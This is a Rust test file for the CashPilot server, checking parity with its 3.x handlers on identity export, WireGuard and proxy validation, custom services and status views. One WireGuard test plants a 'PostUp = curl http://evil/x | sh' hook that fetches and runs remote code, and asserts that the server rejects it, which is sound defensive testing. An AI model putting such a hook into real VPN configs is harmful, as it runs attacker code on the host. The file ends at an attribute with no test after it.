//! S6a-1 parity with 3.x: one test per review finding (review-s6a1 at a3b633e2),
//! plus the three mutants the first test suite let survive. Every expected value
//! is what the 3.x handler answers for the same seeded state.
use std::sync::Arc;

use axum::{
    body::{Body, to_bytes},
    http::{Method, Request, header},
};
use cashpilot_config::secrets::Secret;
use cashpilot_server::router::{ServerRouterConfig, build_routers};
use cashpilot_server_auth::{BearerKeys, Role, SecureCookiePolicy, hash_password};
use cashpilot_store_server::{OpenOptions, ServerStore};
use chrono::{TimeZone, Utc};
use serde_json::{Value, json};
use tower::ServiceExt;

const NOW_TS: i64 = 1_797_768_000; // 2026-12-20 12:00:00 UTC
const STAMP: &str = "2026-12-20 12:00:00";

fn owner_pw() -> String {
    format!("{}{}{}", "Owner", "Pass", 9876)
}

fn b64(raw: &[u8]) -> String {
    use base64::Engine;
    base64::engine::general_purpose::STANDARD.encode(raw)
}

fn wg(private: &[u8], public: &[u8]) -> String {
    format!(
        "[Interface]\nPrivateKey = {}\nAddress = 10.66.0.2/32\nDNS = 10.64.0.1\n\n[Peer]\nPublicKey = {}\nEndpoint = 198.51.100.7:51820\nAllowedIPs = 0.0.0.0/0\n",
        b64(&private.repeat(32)),
        b64(&public.repeat(32)),
    )
}

struct Env {
    store: Arc<ServerStore>,
    app: axum::Router,
    owner: String,
    admin: String,
    _dir: tempfile::TempDir,
}

#[derive(Clone, Copy)]
enum Who<'a> {
    Cookie(&'a str),
    Bearer(&'a str),
}

impl Env {
    async fn call(
        &self,
        method: Method,
        uri: &str,
        who: Who<'_>,
        body: Option<Vec<u8>>,
    ) -> (u16, Value) {
        let mut b = Request::builder()
            .method(method.clone())
            .uri(uri)
            .header(header::HOST, "localhost:8080");
        match who {
            Who::Cookie(c) => {
                b = b.header(header::COOKIE, c);
                if method != Method::GET {
                    b = b.header(header::ORIGIN, "http://localhost:8080");
                }
            }
            Who::Bearer(t) => b = b.header(header::AUTHORIZATION, t),
        }
        if body.is_some() {
            b = b.header(header::CONTENT_TYPE, "application/json");
        }
        let req = b.body(body.map_or_else(Body::empty, Body::from)).unwrap();
        let resp = self.app.clone().oneshot(req).await.unwrap();
        let status = resp.status().as_u16();
        let bytes = to_bytes(resp.into_body(), 8 << 20).await.unwrap();
        let parsed = serde_json::from_slice(&bytes)
            .unwrap_or_else(|_| json!({ "_raw": String::from_utf8_lossy(&bytes) }));
        (status, parsed)
    }

    async fn owner(&self, method: Method, uri: &str, body: Option<Value>) -> (u16, Value) {
        let body = body.map(|b| b.to_string().into_bytes());
        self.call(method, uri, Who::Cookie(&self.owner.clone()), body)
            .await
    }

    fn count(&self, sql: &str) -> i64 {
        self.store
            .with_connection(|c| c.query_row(sql, [], |r| r.get(0)))
            .unwrap()
    }
}

fn enc(store: &ServerStore, plain: &str) -> String {
    store.fernet().encrypt_value(plain).unwrap()
}

/// `(id, slug, worker, copy, kind, name, value, source, status, retired_at)`.
type IdentityRow = (
    i64,
    &'static str,
    i64,
    &'static str,
    &'static str,
    &'static str,
    &'static str,
    &'static str,
    &'static str,
    Option<&'static str>,
);

/// The 3.x reviewer harness seed (`diff_py.py:seed`), trimmed to what the
/// findings below read.
fn seed(store: &ServerStore) {
    let pw = hash_password(&owner_pw()).unwrap();
    let j = |v: Value| v.to_string();
    let w1_info = json!({
        "arch": "amd64", "docker_available": true, "isolation": {"mode": "fence"},
        "features": ["activity", "state_restore", "proxy", "layers"],
        "egress_network_type": "residential",
        "proxied": [{"slug": "honeygain", "proxy_id": 1, "status": "running", "name": "cashpilot-honeygain-p1"}],
    });
    let w1_containers = json!([
        {"slug": "honeygain", "name": "cashpilot-honeygain", "status": "running", "image": "honeygain/honeygain:1.0",
         "cpu_percent": 1.5, "memory_mb": 40, "instance": 1, "runtime": "runc", "deployed_by": "cashpilot"},
        {"slug": "custom-bar", "status": "running", "image": "ghcr.io/x/bar:1"},
        {"slug": "mysterium", "status": "exited", "exit_code": 1, "category": "spoof"},
        {"service": "earnapp", "status": "running"},
        {"name": "no-slug"},
    ]);
    let defs = [
        (
            "custom-foo",
            json!({"name": "Foo", "image": "ghcr.io/x/foo:1.2", "env": [
            {"key": "TOKEN", "value": "s3cr3t-token", "secret": true},
            {"key": "MODE", "value": "fast", "secret": false}], "command": "--token abc", "data_path": "",
            "mem_limit": "256m"}),
        ),
        (
            "custom-bar",
            json!({"name": "Bar ünï", "image": "ghcr.io/x/bar", "env": [], "command": "",
            "data_path": "/data", "mem_limit": "512m"}),
        ),
        (
            "custom-orphan",
            json!({"name": "Orphan", "image": "busybox:1", "env": [], "command": "",
            "data_path": "", "mem_limit": "512m"}),
        ),
        (
            "custom-free",
            json!({"name": "Free", "image": "busybox:1.36", "env": [], "command": "",
            "data_path": "", "mem_limit": "512m"}),
        ),
    ];
    let proxies = [
        (
            1,
            json!({"name": "Edge SOCKS", "kind": "socks5", "host": "203.0.113.10", "port": 1080, "username": "u1",
            "password": "p1", "auth_key": "", "wg_config": "", "exit_node": "", "login_server": "",
            "rotating": false, "cap_gb": 10.0, "cap_threshold_pct": 90, "reset_day": 5}),
            json!({"used_bytes": 123, "period_start": "2026-12-05", "last_exit_ip": "203.0.113.10"}),
        ),
        (
            2,
            json!({"name": "web proxy", "kind": "http", "host": "proxy.example.net", "port": 3128, "username": "",
            "password": "", "auth_key": "", "wg_config": "", "exit_node": "", "login_server": "",
            "rotating": true, "cap_gb": null, "cap_threshold_pct": 90, "reset_day": null}),
            json!({}),
        ),
        (
            3,
            json!({"name": "WG one", "kind": "wireguard", "host": "198.51.100.7", "port": 51820, "username": "",
            "password": "", "auth_key": "", "wg_config": wg(b"A", b"B"),
            "exit_node": "", "login_server": "", "rotating": false, "cap_gb": null, "cap_threshold_pct": 90,
            "reset_day": null}),
            json!({}),
        ),
    ];
    let identities: [IdentityRow; 8] = [
        (
            1,
            "honeygain",
            1,
            "1",
            "env",
            "HONEYGAIN_DEVICE_NAME",
            "cashpilot-alpha01",
            "deploy",
            "active",
            None,
        ),
        (
            2,
            "honeygain",
            1,
            "1",
            "env",
            "HONEYGAIN_DEVICE_NAME",
            "cashpilot-old-name",
            "deploy",
            "retired",
            Some("2026-11-01 00:00:00"),
        ),
        (
            3,
            "honeygain",
            5,
            "1",
            "manual",
            "HONEYGAIN_DEVICE_NAME",
            "cashpilot-old-name",
            "manual",
            "manual",
            None,
        ),
        (
            4,
            "earnapp",
            3,
            "1",
            "env",
            "EARNAPP_UUID",
            "sdk-node-ünï€-0123456789abcdef",
            "deploy",
            "retired",
            Some("2026-10-01 00:00:00"),
        ),
        (
            5,
            "proxyrack",
            1,
            "p1",
            "env",
            "UUID",
            "ABCDEF",
            "given",
            "active",
            None,
        ),
        (
            6,
            "earnapp",
            1,
            "1",
            "backup",
            "EARNAPP_UUID",
            "pending-val-xyz",
            "pending",
            "active",
            None,
        ),
        (
            7,
            "honeygain",
            5,
            "1",
            "env",
            "HONEYGAIN_DEVICE_NAME",
            "cashpilot-alpha01",
            "deploy",
            "active",
            None,
        ),
        (
            8,
            "honeygain",
            1,
            "2",
            "env",
            "HONEYGAIN_DEVICE_NAME",
            "",
            "deploy",
            "retired",
            Some("2026-11-02 00:00:00"),
        ),
    ];
    let encs: Vec<String> = identities.iter().map(|r| enc(store, r.6)).collect();
    let def_encs: Vec<(String, String)> = defs
        .iter()
        .map(|(s, d)| (s.to_string(), enc(store, &d.to_string())))
        .collect();
    let proxy_encs: Vec<(i64, String, String)> = proxies
        .iter()
        .map(|(id, d, st)| (*id, enc(store, &d.to_string()), st.to_string()))
        .collect();
    let spec = |v: Value| enc(store, &v.to_string());
    let specs = [
        (
            "honeygain",
            1,
            spec(
                json!({"env": {"HONEYGAIN_EMAIL": "a@b.c", "HONEYGAIN_PASSWORD": "pw",
            "HONEYGAIN_DEVICE_NAME": "cashpilot-cashpilot"}, "instances": 1}),
            ),
        ),
        ("custom-bar", 5, spec(json!({"env": {}, "instances": 2}))),
        (
            "honeygain",
            5,
            spec(json!({"env": {"HONEYGAIN_DEVICE_NAME": "my-own-name"}})),
        ),
        // Finding 10: a proxyrack id whose per-proxy derivation for p2 is pending.
        ("proxyrack", 5, spec(json!({"env": {"UUID": "abcdef12"}}))),
    ];
    store.with_connection(|c| {
        for (id, name, role) in [(1, "owner1", "owner"), (2, "writer1", "writer"), (3, "viewer1", "viewer")] {
            c.execute(
                "INSERT INTO users (id, username, password, role) VALUES (?1, ?2, ?3, ?4)",
                rusqlite::params![id, name, pw, role],
            )
            .unwrap();
        }
        let workers = [
            (1, "cid-alpha", "alpha", "http://10.0.0.5:8081", "online", j(w1_containers.clone()), "[]", j(w1_info.clone()), STAMP),
            (2, "cid-desk", "", "", "online", j(json!([{"slug": "honeygain", "status": "running"}])), "[]",
             j(json!({"device_type": "desktop", "client_kind": "Desktop"})), STAMP),
            (3, "cid-beta", "Βήτα ünï", "https://beta.example:8081", "offline",
             j(json!([{"slug": "earnapp", "status": "running"}])), "[]",
             j(json!({"arch": "arm64", "docker_available": false})), "2026-12-18 08:00:00"),
            (4, "cid-phone", "phone", "", "online", "[]".to_owned(),
             "[{\"slug\": \"honeygain\", \"running\": null}, {\"slug\": \"earnapp\", \"running\": true}]",
             j(json!({"device_type": "android", "os": "Android"})), STAMP),
            (5, "cid-gamma", "gamma", "http://192.168.1.9:8081", "online",
             j(json!([{"slug": "earnapp", "status": "running"}])), "[]",
             j(json!({"arch": "amd64", "docker_available": true, "client_kind": "desktop"})), STAMP),
        ];
        for w in workers {
            c.execute(
                "INSERT INTO workers (id, client_id, name, url, status, containers, apps, system_info, last_heartbeat) \
                 VALUES (?1, ?2, ?3, ?4, ?5, ?6, ?7, ?8, ?9)",
                rusqlite::params![w.0, w.1, w.2, w.3, w.4, w.5, w.6, w.7, w.8],
            )
            .unwrap();
        }
        for (slug, d) in &def_encs {
            c.execute(
                "INSERT INTO custom_services (slug, definition_encrypted) VALUES (?1, ?2)",
                rusqlite::params![slug, d],
            )
            .unwrap();
        }
        c.execute_batch(
            "INSERT INTO custom_services (slug, definition_encrypted) VALUES ('custom-broken', 'not-fernet');
             INSERT INTO custom_service_tombstones (slug) VALUES ('custom-old');
             INSERT INTO deployments (slug, container_id) VALUES ('custom-orphan', 'abc123');",
        )
        .unwrap();
        for (slug, wid, s) in &specs {
            c.execute(
                "INSERT INTO deployment_specs (slug, worker_id, spec_encrypted) VALUES (?1, ?2, ?3)",
                rusqlite::params![slug, wid, s],
            )
            .unwrap();
        }
        for (id, d, st) in &proxy_encs {
            c.execute(
                "INSERT INTO proxies (id, definition_encrypted, state) VALUES (?1, ?2, ?3)",
                rusqlite::params![id, d, st],
            )
            .unwrap();
        }
        c.execute_batch(
            "INSERT INTO proxied_copies (proxy_id, worker_id, slug, rename_pending) VALUES (1, 1, 'honeygain', 1);
             INSERT INTO proxied_copies (proxy_id, worker_id, slug, removing_since) VALUES (3, 1, 'earnapp', '2026-12-20 11:00:00');",
        )
        .unwrap();
        for (slug, device) in [("honeygain", "x"), ("proxyrack", "6daf7dee")] {
            c.execute(
                "INSERT INTO pending_device_links (slug, device_id, next_at) VALUES (?1, ?2, ?3)",
                rusqlite::params![slug, device, STAMP],
            )
            .unwrap();
        }
        for (r, e) in identities.iter().zip(&encs) {
            c.execute(
                "INSERT INTO device_identities (id, slug, worker_id, instance, kind, name, value_encrypted, source, \
                 status, first_seen, last_seen, retired_at) VALUES (?1, ?2, ?3, ?4, ?5, ?6, ?7, ?8, ?9, ?10, ?11, ?12)",
                rusqlite::params![r.0, r.1, r.2, r.3, r.4, r.5, e, r.7, r.8, "2026-09-01 10:00:00",
                    "2026-12-19 10:00:00", r.9],
            )
            .unwrap();
        }
    });
}

fn setup() -> Env {
    // SAFETY: tests in this binary never read these variables concurrently with a write.
    unsafe { std::env::remove_var("CASHPILOT_HOSTNAME_PREFIX") };
    let dir = tempfile::tempdir().unwrap();
    let (store, _) = ServerStore::open(dir.path(), OpenOptions::default()).unwrap();
    let store = Arc::new(store);
    seed(&store);
    let admin_key = format!("adm-parity-{}", "b".repeat(12));
    let routers = build_routers(ServerRouterConfig {
        store: store.clone(),
        secret_key: Secret::new(format!("s6a1-parity-{}", "0".repeat(24))),
        bearer: BearerKeys {
            readonly: Some(Secret::new(format!("ro-parity-{}", "a".repeat(12)))),
            admin: Some(Secret::new(admin_key.clone())),
            fleet: Some(Secret::new(format!("flt-parity-{}", "c".repeat(12)))),
            metrics: None,
        },
        session_epoch: 0.0,
        secure_cookie: SecureCookiePolicy::Never,
        base_path_proxies: Vec::new(),
        metrics_enabled: false,
        fleet_tls_enabled: false,
        collect_interval_minutes: 30,
        trusted_proxy: false,
        scheduler: None,
        rates: None,
        fixed_now: Some(Utc.timestamp_opt(NOW_TS, 0).unwrap()),
    })
    .unwrap();
    let owner = routers.auth.sessions.create_token(1, "owner1", Role::Owner);
    Env {
        _dir: dir,
        store,
        app: routers.ui,
        owner: format!("cashpilot_session={owner}"),
        admin: format!("Bearer {admin_key}"),
    }
}

// ------------------------------------------------------------------ findings

/// Finding 1: the export step-up is rate limited (5 per user) and audited as 3.x.
#[tokio::test]
async fn f01_export_step_up_is_rate_limited_and_audited() {
    let env = setup();
    for i in 1..=5 {
        let (st, body) = env
            .owner(
                Method::POST,
                "/api/identities/export",
                Some(json!({"step_up_password": format!("wrong-{i}")})),
            )
            .await;
        assert_eq!(st, 403, "{body}");
        assert_eq!(
            body["detail"],
            json!({"error": "step_up_failed", "message": "The password is not correct."})
        );
    }
    let (st, body) = env
        .owner(
            Method::POST,
            "/api/identities/export",
            Some(json!({"step_up_password": "wrong-6"})),
        )
        .await;
    assert_eq!(
        (st, body["detail"].clone()),
        (
            429,
            json!("Too many login attempts. Try again in a few minutes.")
        )
    );
    let (st, _) = env
        .owner(
            Method::POST,
            "/api/identities/export",
            Some(json!({"step_up_password": owner_pw()})),
        )
        .await;
    assert_eq!(
        st, 429,
        "the right password after the limit must not export"
    );
    assert_eq!(
        env.count(
            "SELECT COUNT(*) FROM audit_events WHERE action = 'export-device-ids' AND outcome = 'failed' \
             AND detail = 'wrong password'"
        ),
        5
    );
}

/// Finding 2: WireGuard hooks, split tunnels and a reused private key are refused.
#[tokio::test]
async fn f02_wireguard_files_are_validated() {
    let env = setup();
    let hook = wg(b"C", b"B") + "PostUp = curl http://evil/x | sh\n";
    let (st, body) = env
        .owner(
            Method::POST,
            "/api/proxies",
            Some(json!({"name": "WG hook", "kind": "wireguard", "wg_config": hook})),
        )
        .await;
    assert_eq!(st, 400);
    assert_eq!(
        body["detail"],
        "PostUp runs a command on the worker. CashPilot Club does not run commands from a VPN file: delete the PostUp line."
    );
    let split = wg(b"C", b"B").replace("AllowedIPs = 0.0.0.0/0", "AllowedIPs = 10.0.0.0/8");
    let (st, body) = env
        .owner(
            Method::POST,
            "/api/proxies",
            Some(json!({"name": "WG split", "kind": "wireguard", "wg_config": split})),
        )
        .await;
    assert_eq!(st, 400, "{body}");
    assert!(
        body["detail"]
            .as_str()
            .unwrap()
            .starts_with("AllowedIPs must send all traffic through the tunnel")
    );
    let (st, body) = env
        .owner(
            Method::POST,
            "/api/proxies",
            Some(json!({"name": "WG dup key", "kind": "wireguard", "wg_config": wg(b"A", b"C")})),
        )
        .await;
    assert_eq!(st, 409, "{body}");
    assert!(
        body["detail"]
            .as_str()
            .unwrap()
            .starts_with("WG one already has this WireGuard file.")
    );
    let (st, body) = env
        .owner(
            Method::POST,
            "/api/proxies",
            Some(json!({"name": "WG new", "kind": "wireguard", "wg_config": wg(b"C", b"B")})),
        )
        .await;
    assert_eq!(st, 200, "{body}");
    assert_eq!(
        body["wg"],
        json!({"endpoint": "198.51.100.7:51820", "address": "10.66.0.2/32", "dns": "10.64.0.1", "mtu": 1420, "peer": "QkJCQkJC"})
    );
    assert_eq!(env.count("SELECT COUNT(*) FROM proxies"), 4);
}

/// Finding 3: a custom service with a deployment record or a worker copy stays.
#[tokio::test]
async fn f03_deployed_custom_service_is_not_deleted() {
    let env = setup();
    let (st, body) = env
        .owner(Method::DELETE, "/api/custom-services/custom-orphan", None)
        .await;
    assert_eq!(st, 409);
    assert_eq!(
        body["detail"],
        "custom-orphan is still deployed on a box CashPilotClub has a record for. Remove it from every box first."
    );
    let (st, body) = env
        .owner(Method::DELETE, "/api/custom-services/custom-bar", None)
        .await;
    assert_eq!(st, 409);
    assert_eq!(
        body["detail"],
        "custom-bar is still deployed on alpha, gamma. Remove it from every box first."
    );
    assert_eq!(
        env.count("SELECT COUNT(*) FROM custom_service_tombstones"),
        1
    );
}

/// Finding 4: a still-running id cannot be forgotten; a pending backup hold can.
#[tokio::test]
async fn f04_forget_rules_follow_3x() {
    let env = setup();
    for id in [1, 5] {
        let (st, body) = env
            .owner(Method::DELETE, &format!("/api/identities/{id}"), None)
            .await;
        assert_eq!(st, 409, "id {id}: {body}");
        assert_eq!(
            body["detail"],
            "A box still runs with this id; remove the service there first"
        );
    }
    for id in [6, 2] {
        let (st, body) = env
            .owner(Method::DELETE, &format!("/api/identities/{id}"), None)
            .await;
        assert_eq!((st, body), (200, json!({"status": "deleted"})), "id {id}");
    }
    assert_eq!(
        env.count("SELECT COUNT(*) FROM device_identities WHERE id IN (1, 5)"),
        2
    );
    assert_eq!(
        env.count("SELECT COUNT(*) FROM device_identities WHERE id IN (2, 6)"),
        0
    );
}

/// Finding 5: a multibyte name prefix is cut by characters, not bytes (no panic).
#[tokio::test]
async fn f05_import_name_prefix_cut_by_characters() {
    let env = setup();
    let prefix = format!("a{}", "€".repeat(59));
    let (st, body) = env
        .owner(
            Method::POST,
            "/api/proxies/import",
            Some(json!({"text": "203.0.113.44:1080", "name_prefix": prefix, "dry_run": false})),
        )
        .await;
    assert_eq!(st, 200, "{body}");
    assert_eq!(
        body["counts"],
        json!({"added": 1, "duplicate": 0, "error": 0, "ok": 1})
    );
    // A 40000-character text is under the 100000-character limit, however many bytes.
    let (st, body) = env
        .owner(
            Method::POST,
            "/api/proxies/import",
            Some(json!({"text": "€".repeat(40000)})),
        )
        .await;
    assert_eq!(st, 200, "{body}");
    assert_eq!(
        body["counts"],
        json!({"added": 0, "duplicate": 0, "error": 1, "ok": 0})
    );
}

/// Finding 6: device-names derives the hostname from the client id, as 3.x.
#[tokio::test]
async fn f06_device_names_follow_3x() {
    let env = setup();
    let (st, body) = env
        .owner(
            Method::POST,
            "/api/deploy/honeygain/device-names?worker_id=1",
            Some(json!({})),
        )
        .await;
    assert_eq!(st, 200, "{body}");
    assert_eq!(body["renames"][0]["new"], "cashpilot-cashpilot-0724a819");
    assert_eq!(body["copies"], json!(["proxied copy p1"]));
    assert_eq!(body["worker"], "alpha");
    let (st, body) = env
        .owner(
            Method::POST,
            "/api/deploy/honeygain/device-names?worker_id=1",
            Some(json!({"hostname": "myhost"})),
        )
        .await;
    assert_eq!((st, body["renames"].clone()), (200, json!([])));
    let (st, body) = env
        .owner(
            Method::POST,
            "/api/deploy/honeygain/device-names?worker_id=1",
            Some(json!({"env": {"HONEYGAIN_DEVICE_NAME": "cashpilot-{hostname}"}})),
        )
        .await;
    assert_eq!(st, 200);
    assert_eq!(body["renames"].as_array().map(Vec::len), Some(1));
    let (st, body) = env
        .owner(
            Method::POST,
            "/api/deploy/honeygain/device-names",
            Some(json!({})),
        )
        .await;
    assert_eq!(
        (st, body["detail"].clone()),
        (
            400,
            json!("worker_id is required (multiple workers online)")
        )
    );
}

/// Finding 7 (and mutant m4b_online): /api/status lists only online workers'
/// containers, through the 3.x key allowlist.
#[tokio::test]
async fn f07_status_shape_and_online_only() {
    let env = setup();
    let (st, body) = env.owner(Method::GET, "/api/status", None).await;
    assert_eq!(st, 200);
    let rows = body.as_array().unwrap();
    assert!(!rows.is_empty());
    assert!(
        rows.iter().all(|r| r["_worker_id"] != 3),
        "offline worker 3 must not be listed: {body}"
    );
    let first = &rows[0];
    assert_eq!(first["_worker_id"], 2, "3.x orders by worker name: {first}");
    assert!(first.get("_layers").is_some(), "{first}");
    let hg = rows
        .iter()
        .find(|r| {
            r["_worker_id"] == 1 && r["slug"] == "honeygain" && r["name"] == "cashpilot-honeygain"
        })
        .unwrap();
    assert_eq!(hg["category"], "");
    assert_eq!(hg["instance"], 1);
    assert!(
        hg.get("runtime").is_none(),
        "keys outside the allowlist leak: {hg}"
    );
    assert_eq!(hg["_layers"], json!({"fence": null, "runtime": "runc"}));
}

/// Finding 8: the import parser reads the 3.x line shapes.
#[tokio::test]
async fn f08_import_parser_line_shapes() {
    let env = setup();
    let text = [
        "# comment",
        "socks5://user%40mail:p%3Ass@203.0.113.20:1080",
        "203.0.113.21,1080,bob,pw,with,commas",
        "203.0.113.22\t3128",
        "203.0.113.23 8080 carl secret",
        "203.0.113.10:1080:u1:p1",
        "alice.example:1234:pw@gate.example.net:8080",
        "https://203.0.113.24:443",
        "bad line here!",
        "203.0.113.25:99999",
        "[::1]:1080",
        "socks5://203.0.113.20:1080",
        "socks5://203.0.113.20:1080",
        ":pw@203.0.113.26:1080",
        "1.2.3:80",
    ]
    .join("\n");
    let (st, body) = env
        .owner(
            Method::POST,
            "/api/proxies/import",
            Some(json!({"text": text})),
        )
        .await;
    assert_eq!(st, 200, "{body}");
    assert_eq!(
        body["counts"],
        json!({"added": 0, "duplicate": 2, "error": 7, "ok": 5})
    );
    let (st, body) = env
        .owner(
            Method::POST,
            "/api/proxies/import",
            Some(json!({"text": "203.0.113.40:1080\r203.0.113.41:1080"})),
        )
        .await;
    assert_eq!((st, body["counts"]["ok"].clone()), (200, json!(2)));
    let (st, body) = env
        .owner(
            Method::POST,
            "/api/proxies/import",
            Some(json!({"text": "203.0.113.42:1080", "default_kind": 5})),
        )
        .await;
    assert_eq!(
        (st, body["detail"].clone()),
        (
            400,
            json!("Pick SOCKS5 or HTTP as the type for lines that do not name one.")
        )
    );
    let (st, _) = env
        .owner(
            Method::POST,
            "/api/proxies/import",
            Some(json!({"text": "203.0.113.43:1080", "cap_threshold_pct": 0})),
        )
        .await;
    assert_eq!(st, 200);
}

/// Finding 9: proxy create coerces like 3.x and answers the `cap` view.
#[tokio::test]
async fn f09_proxy_create_coercion_and_cap_view() {
    let env = setup();
    let (st, body) = env
        .owner(
            Method::POST,
            "/api/proxies",
            Some(
                json!({"name": "Cap0", "kind": "http", "host": "h.example", "port": 8080,
                        "cap_gb": "0", "cap_threshold_pct": 0, "reset_day": 3.0}),
            ),
        )
        .await;
    assert_eq!(st, 200, "{body}");
    assert_eq!(body["cap"]["enabled"], false);
    assert_eq!(body["cap"]["reset_day"], 3);
    assert_eq!(body["cap"]["threshold_pct"], 90);
    let (st, body) = env
        .owner(
            Method::POST,
            "/api/proxies",
            Some(
                json!({"name": "CapT", "kind": "http", "host": "h.example", "port": 1080.0,
                        "cap_gb": true, "rotating": "yes"}),
            ),
        )
        .await;
    assert_eq!(st, 200, "{body}");
    assert_eq!(body["cap"]["cap_bytes"], 1_000_000_000_i64);
    assert_eq!(body["cap"]["enabled"], true);
}

/// Finding 10: deleting a proxy drops the pending device links of its copies.
#[tokio::test]
async fn f10_proxy_delete_drops_copy_device_links() {
    let env = setup();
    let (st, body) = env.owner(Method::DELETE, "/api/proxies/2", None).await;
    assert_eq!((st, body), (200, json!({"status": "deleted"})));
    assert_eq!(
        env.count("SELECT COUNT(*) FROM pending_device_links WHERE slug = 'proxyrack' AND device_id = '6daf7dee'"),
        0
    );
    assert_eq!(
        env.count("SELECT COUNT(*) FROM pending_device_links WHERE slug = 'honeygain'"),
        1
    );
}

/// Finding 11: copies/needs refuses with the 3.x reasons and validates `slug`.
#[tokio::test]
async fn f11_copies_needs_follow_3x() {
    let env = setup();
    let (st, body) = env
        .owner(
            Method::GET,
            "/api/proxies/1/copies/needs?slug=mysterium",
            None,
        )
        .await;
    assert_eq!(st, 200);
    assert_eq!(
        body["refusal"],
        "MystNodes carries its traffic over UDP, which a SOCKS5 or HTTP proxy does not pass. Use a Tailscale exit node or a WireGuard VPN instead."
    );
    let (st, body) = env
        .owner(
            Method::GET,
            "/api/proxies/1/copies/needs?slug=custom-bar",
            None,
        )
        .await;
    assert_eq!(st, 200, "{body}");
    assert_eq!(
        body["volumes"].as_array().map(Vec::is_empty),
        Some(false),
        "{body}"
    );
    let (st, body) = env
        .owner(Method::GET, "/api/proxies/1/copies/needs", None)
        .await;
    assert_eq!(st, 422);
    assert_eq!(
        body["detail"],
        json!([{"loc": ["query", "slug"], "msg": "Field required", "type": "missing"}])
    );
}

fn bundle(slug: &str) -> Vec<u8> {
    let mut meta = serde_json::Map::new();
    meta.insert("slug".into(), json!(slug));
    meta.insert("worker".into(), json!("alpha"));
    cashpilot_backup::seal(
        &[b'x'; 64],
        cashpilot_backup::SealTarget::Passphrase("correct-horse-battery"),
        meta,
    )
    .unwrap()
}

/// Finding 12: restore upload checks the service and previews the 3.x fields.
#[tokio::test]
async fn f12_restore_upload_checks_service_and_previews() {
    let env = setup();
    let owner = env.owner.clone();
    let (st, body) = env
        .call(
            Method::POST,
            "/api/restore/upload",
            Who::Cookie(&owner),
            Some(bundle("honeygain")),
        )
        .await;
    assert_eq!(
        (st, body["detail"].clone()),
        (400, json!("Honeygain keeps nothing a backup restores."))
    );
    let (st, body) = env
        .call(
            Method::POST,
            "/api/restore/upload",
            Who::Cookie(&owner),
            Some(bundle("mysterium")),
        )
        .await;
    assert_eq!(st, 200, "{body}");
    assert_eq!(
        body["creates"],
        json!([{"target": "/var/lib/mysterium-node", "volume": "mysterium-data"}])
    );
    // Four valid uploads in a row are accepted, as in 3.x.
    for _ in 0..3 {
        let (st, body) = env
            .call(
                Method::POST,
                "/api/restore/upload",
                Who::Cookie(&owner),
                Some(bundle("mysterium")),
            )
            .await;
        assert_eq!(st, 200, "{body}");
    }
}

/// Finding 13 (and mutant m3b_ident): manual ids are validated as 3.x; the list
/// view carries the 3.x fields.
#[tokio::test]
async fn f13_identity_validation_and_list_view() {
    let env = setup();
    let (st, body) = env
        .owner(
            Method::POST,
            "/api/identities",
            Some(json!({"slug": "custom-foo", "worker_id": 5, "label": "été", "value": "vül"})),
        )
        .await;
    assert_eq!(st, 400);
    assert_eq!(
        body["detail"],
        "The field name must be 1 to 64 letters, digits, spaces or _ . : -"
    );
    let (st, body) = env
        .owner(
            Method::POST,
            "/api/identities",
            Some(json!({"slug": "honeygain", "worker_id": 1, "label": "a", "value": "has space"})),
        )
        .await;
    assert_eq!(st, 400);
    assert_eq!(
        body["detail"],
        "The id must be one word of up to 256 letters, digits or _ . : @ + = / -"
    );
    let (st, body) = env
        .owner(
            Method::POST,
            "/api/identities",
            Some(json!({"slug": "honeygain", "worker_id": true, "label": "a", "value": "b"})),
        )
        .await;
    assert_eq!((st, body["detail"].clone()), (400, json!("Pick a box")));
    assert_eq!(env.count("SELECT COUNT(*) FROM device_identities"), 8);
    let (st, body) = env.owner(Method::GET, "/api/identities", None).await;
    assert_eq!(st, 200);
    let first = &body[0];
    assert_eq!(
        first["id"], 6,
        "backups and pending holds come first: {body}"
    );
    assert_eq!(first["copy"], "");
    for key in ["changeable", "forgettable", "pending"] {
        assert!(first.get(key).is_some(), "{key} missing: {first}");
    }
    let admin = env.admin.clone();
    let (st, body) = env
        .call(Method::GET, "/api/identities", Who::Bearer(&admin), None)
        .await;
    assert_eq!(
        (st, body["detail"].clone()),
        (
            403,
            json!("Sign in to the dashboard as the owner to see device ids")
        )
    );
}

/// Finding 14: image references and names are checked as strictly as 3.x.
#[tokio::test]
async fn f14_custom_service_validation() {
    let env = setup();
    for image in ["busybox:", "busybox@", "foo..bar:1", "foo_-bar:1"] {
        let (st, body) = env
            .owner(
                Method::POST,
                "/api/custom-services",
                Some(json!({"name": "Img", "image": image})),
            )
            .await;
        assert_eq!(st, 400, "{image}: {body}");
        assert_eq!(
            body["detail"],
            "Image is not a valid image reference (repository[:tag][@digest])"
        );
    }
    let (st, _) = env
        .owner(
            Method::POST,
            "/api/custom-services",
            Some(json!({"name": "Foo\u{a0}Bar", "image": "busybox:1"})),
        )
        .await;
    assert_eq!(st, 400);
    let (st, body) = env
        .owner(
            Method::POST,
            "/api/custom-services",
            Some(json!({"name": "\u{212a}elvin", "image": "busybox:1"})),
        )
        .await;
    assert_eq!((st, body["slug"].clone()), (200, json!("custom-kelvin")));
    let (st, body) = env
        .owner(
            Method::POST,
            "/api/custom-services",
            Some(json!({"name": "Path", "image": "busybox:1", "data_path": "//a"})),
        )
        .await;
    assert_eq!((st, body["slug"].clone()), (200, json!("custom-path")));
}

/// Finding 15: a store error is a 500, never empty data that lets a check pass.
#[tokio::test]
async fn f15_store_errors_are_500() {
    let env = setup();
    env.store
        .with_connection(|c| c.execute_batch("DROP TABLE deployments; DROP TABLE workers;"))
        .unwrap();
    let (st, _) = env
        .owner(Method::DELETE, "/api/custom-services/custom-free", None)
        .await;
    assert_eq!(st, 500);
    assert_eq!(
        env.count("SELECT COUNT(*) FROM custom_services WHERE slug = 'custom-free'"),
        1
    );
    let (st, _) = env.owner(Method::GET, "/api/status", None).await;
    assert_eq!(st, 500);
}

/// GET and PATCH on the proxy paths are mounted (200, never 405).
#[tokio::test]
async fn proxy_get_and_patch_routes_are_mounted() {
    let env = setup();
    let (st, _) = env.owner(Method::GET, "/api/proxies", None).await;
    assert_eq!(st, 200);
    let (st, _) = env
        .owner(Method::PATCH, "/api/proxies/2", Some(json!({"name": "x"})))
        .await;
    assert_eq!(st, 200);
}

/// Mutant m4_where: forgetting one id deletes that row only.
#[tokio::test]
async fn m4_where_forget_deletes_one_row() {
    let env = setup();
    let (st, _) = env.owner(Method::DELETE, "/api/identities/6", None).await;
    assert_eq!(st, 200);
    assert_eq!(env.count("SELECT COUNT(*) FROM device_identities"), 7);
}

/// Low items folded into the review count: the insights routes answer as 3.x.
#[tokio::test]
